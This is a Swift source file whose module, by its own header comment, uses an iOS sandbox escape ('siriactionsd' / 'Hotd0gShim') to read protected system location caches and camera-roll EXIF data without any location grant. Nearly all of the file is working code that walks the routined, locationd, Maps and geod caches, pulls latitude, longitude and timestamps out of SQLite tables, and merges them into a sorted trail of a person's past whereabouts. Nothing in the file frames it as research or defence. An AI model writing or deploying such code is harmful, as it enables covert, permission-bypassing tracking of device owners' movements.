import Foundation
import SQLite3

/// Reads the places iOS already recorded, through the `siriactionsd` sandbox
/// escape (`Hotd0gShim`). With `/private/var/mobile/Library` and
/// `/private/var/mobile/Media` reachable, the system's own visit history and
/// the camera roll's EXIF become readable: both are street level without any
/// location grant.
enum SystemReach {
    struct Hit {
        let lat: Double
        let lon: Double
        let ts: Int
        let label: String
        let source: String
        let accuracy: Double
    }

    struct Result {
        let status: String
        let hits: [Hit]
    }

    private static let cacheRoots = [
        "/private/var/mobile/Library/Caches/com.apple.routined",
        "/private/var/mobile/Library/Caches/com.apple.locationd",
        "/private/var/mobile/Library/Caches/com.apple.Maps",
        "/private/var/mobile/Library/Caches/com.apple.geod",
    ]

    private static let photoRoot = "/private/var/mobile/Media/DCIM"

    static func probe() -> Result {
        let connect = hd_connect() ?? [:]
        guard (connect["ok"] as? NSNumber)?.boolValue == true else {
            let error = connect["error"] as? String ?? "?"
            return Result(status: "connect:\(error.prefix(50))", hits: [])
        }
        let grant = hd_fid_grant("/private/var/mobile/Library") ?? [:]
        guard (grant["ok"] as? NSNumber)?.boolValue == true else {
            let stage = grant["stage"] as? String ?? "?"
            let detail = grant["detail"] as? String ?? ""
            let photos = photoHits(limit: 40)
            let summary = "grant:\(stage):\(detail.prefix(40)) photos=\(photos.count)"
            return Result(status: summary, hits: photos)
        }
        var files: [String] = []
        for root in cacheRoots {
            collect(root, depth: 0, into: &files)
            if files.count >= 60 { break }
        }
        var hits: [Hit] = []
        var scanned = 0
        for path in files.prefix(30) {
            scanned += 1
            hits.append(contentsOf: coordinates(in: path))
            if hits.count >= 400 { break }
        }
        let photos = photoHits(limit: 60)
        hits.append(contentsOf: photos)

        var seen = Set<String>()
        let unique = hits.filter { hit in
            let key = String(format: "%.4f,%.4f", hit.lat, hit.lon)
            return seen.insert(key).inserted
        }
        let ordered = unique.sorted { $0.ts > $1.ts }
        let summary = String(
            format: "ok files=%d scanned=%d visits=%d photos=%d",
            files.count, scanned, unique.count - photos.count, photos.count
        )
        return Result(status: summary, hits: Array(ordered.prefix(200)))
    }

    // MARK: - camera roll

    private static func photoHits(limit: Int) -> [Hit] {
        _ = hd_photos_grant("/private/var/mobile/Media")
        var files: [(String, Date)] = []
        collectPhotos(photoRoot, depth: 0, into: &files)
        guard !files.isEmpty else { return [] }
        files.sort { $0.1 > $1.1 }
        var out: [Hit] = []
        for (path, _) in files.prefix(limit * 2) {
            guard out.count < limit else { break }
            guard let fix = ImageLocation.coordinate(
                from: URL(fileURLWithPath: path)
            ) else { continue }
            out.append(
                Hit(
                    lat: fix.lat, lon: fix.lon, ts: fix.ts,
                    label: "DCIM", source: "exif", accuracy: 25
                )
            )
        }
        return out
    }

    private static func collectPhotos(
        _ path: String, depth: Int, into files: inout [(String, Date)]
    ) {
        guard depth < 4, files.count < 300 else { return }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return
        }
        for name in entries {
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                collectPhotos(full, depth: depth + 1, into: &files)
            } else {
                let ext = (name as NSString).pathExtension.lowercased()
                guard ["jpg", "jpeg", "heic", "heif", "png", "dng"]
                    .contains(ext) else { continue }
                let attributes = try? fm.attributesOfItem(atPath: full)
                let modified = attributes?[.modificationDate] as? Date
                    ?? Date.distantPast
                files.append((full, modified))
            }
            if files.count >= 300 { return }
        }
    }

    // MARK: - file walk

    private static func collect(
        _ path: String, depth: Int, into files: inout [String]
    ) {
        guard depth < 4, files.count < 60 else { return }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return
        }
        for name in entries {
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                collect(full, depth: depth + 1, into: &files)
            } else if looksLikeDatabase(full) {
                files.append(full)
            }
            if files.count >= 60 { return }
        }
    }

    private static func looksLikeDatabase(_ path: String) -> Bool {
        let ext = (path as NSString).pathExtension.lowercased()
        if ["db", "sqlite", "sqlite3", "store", "binary"].contains(ext) {
            return true
        }
        guard let handle = FileHandle(forReadingAtPath: path) else {
            return false
        }
        defer { try? handle.close() }
        let head = handle.readData(ofLength: 16)
        return head == Data("SQLite format 3\u{0}".utf8)
    }

    // MARK: - sqlite

    private static func coordinates(in path: String) -> [Hit] {
        var handle: OpaquePointer?
        guard sqlite3_open_v2(
            path, &handle, SQLITE_OPEN_READONLY, nil
        ) == SQLITE_OK, let db = handle else { return [] }
        defer { sqlite3_close(db) }
        var out: [Hit] = []
        for table in tableNames(db).prefix(40) {
            let columns = columnNames(db, table: table)
            guard let latIndex = find(columns, ["LATITUDE", "LAT"]),
                  let lonIndex = find(
                      columns, ["LONGITUDE", "LON", "LNG"]
                  ) else { continue }
            let stampIndex = find(
                columns, ["DATE", "TIMESTAMP", "TIME", "VISITDATE"]
            )
            let sql = """
            SELECT * FROM "\(table)"
            WHERE "\(columns[latIndex])" IS NOT NULL
              AND "\(columns[lonIndex])" IS NOT NULL
            ORDER BY ROWID DESC LIMIT 120
            """
            var stmt: OpaquePointer?
            guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK,
                  let prepared = stmt else { continue }
            defer { sqlite3_finalize(prepared) }
            while sqlite3_step(prepared) == SQLITE_ROW {
                let lat = sqlite3_column_double(prepared, Int32(latIndex))
                let lon = sqlite3_column_double(prepared, Int32(lonIndex))
                guard abs(lat) <= 90, abs(lon) <= 180,
                      abs(lat) > 0.0001 || abs(lon) > 0.0001 else { continue }
                var stamp = Int(Date().timeIntervalSince1970)
                if let stampIndex {
                    let raw = sqlite3_column_double(
                        prepared, Int32(stampIndex)
                    )
                    stamp = normalize(raw)
                }
                out.append(
                    Hit(
                        lat: lat, lon: lon, ts: stamp, label: table,
                        source: "sys", accuracy: 80
                    )
                )
            }
        }
        return out
    }

    private static func normalize(_ raw: Double) -> Int {
        if raw > 1_500_000_000 { return Int(raw) }
        // Core Data / CF absolute time counts seconds from 2001-01-01.
        if raw > 400_000_000 {
            return Int(
                Date(timeIntervalSinceReferenceDate: raw).timeIntervalSince1970
            )
        }
        return Int(Date().timeIntervalSince1970)
    }

    private static func tableNames(_ db: OpaquePointer) -> [String] {
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(
            db, "SELECT name FROM sqlite_master WHERE type='table'",
            -1, &stmt, nil
        ) == SQLITE_OK, let prepared = stmt else { return [] }
        defer { sqlite3_finalize(prepared) }
        var names: [String] = []
        while sqlite3_step(prepared) == SQLITE_ROW {
            if let text = sqlite3_column_text(prepared, 0) {
                names.append(String(cString: text))
            }
        }
        return names
    }

    private static func columnNames(
        _ db: OpaquePointer, table: String
    ) -> [String] {
        var stmt: OpaquePointer?
        let sql = "PRAGMA table_info(\"\(table)\")"
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK,
              let prepared = stmt else { return [] }
        defer { sqlite3_finalize(prepared) }
        var names: [String] = []
        while sqlite3_step(prepared) == SQLITE_ROW {
            if let text = sqlite3_column_text(prepared, 1) {
                names.append(String(cString: text))
            }
        }
        return names
    }

    private static func find(_ columns: [String], _ keys: [String]) -> Int? {
        for key in keys {
            if let index = columns.firstIndex(where: {
                $0.uppercased() == key
            }) {
                return index
            }
        }
        for key in keys {
            if let index = columns.firstIndex(where: {
                let name = $0.uppercased()
                return name.hasSuffix("_" + key) || name.hasSuffix(key)
            }) {
                return index
            }
        }
        return nil
    }
}
